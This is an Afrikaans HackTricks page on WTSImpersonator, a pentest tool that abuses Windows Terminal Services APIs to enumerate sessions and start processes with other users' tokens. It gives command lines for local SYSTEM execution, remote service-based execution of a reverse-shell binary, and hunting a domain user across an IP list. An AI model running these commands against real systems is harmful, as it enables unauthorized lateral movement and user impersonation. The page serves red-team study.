# <span class="translation-source-anchor" id="wts-impersonator"></span>WTS-nabootser

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, deur Omri Baso, gebruik Windows Terminal Services-API's wat via die `\\pipe\LSM_API_service` RPC-benoemde pyp beskikbaar gestel word om aangemelde sessies op te som en 'n proses met 'n geselekteerde gebruiker se token te begin. Dit ondersteun plaaslike opsomming en uitvoering, asook afgeleë diensgebaseerde werkvloeie.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Kernfunksionaliteit

Die plaaslike uitvoeringsvloei gebruik die volgende API-volgorde:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Modules en gebruik

- **Som gebruikers op:** Die nutsding kan sessies op die plaaslike of 'n afgeleë gasheer opsom.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Spesifiseer 'n IP-adres of gasheernaam vir gebruik op afstand:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Voer opdragte uit:** Die `exec`- en `exec-remote`-modules benodig 'n dienskonteks. Microsoft dokumenteer dat `WTSQueryUserToken` vereis dat die oproeper as `LocalSystem` met die `SE_TCB_NAME`-voorreg loop.<sup>[[2]](#references)</sup>

  - Plaaslike opdraguitvoering:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec kan 'n `LocalSystem`-opdragprompt begin om te toets:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Afgeleë opdraguitvoering:** Die afgeleë modus skep 'n diens op die teiken in 'n PsExec-agtige werkvloei en vereis dus regte om daardie diens te installeer en te begin.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Soek na gebruikers:** Die `user-hunter`-module deursoek 'n gasheerlys vir 'n genoemde gebruiker se sessie en probeer om die verskafde program in daardie konteks uit te voer.<sup>[[1]](#references)</sup>
  - Gebruiksvoorbeeld:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: `WTSQueryUserToken`-funksie](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
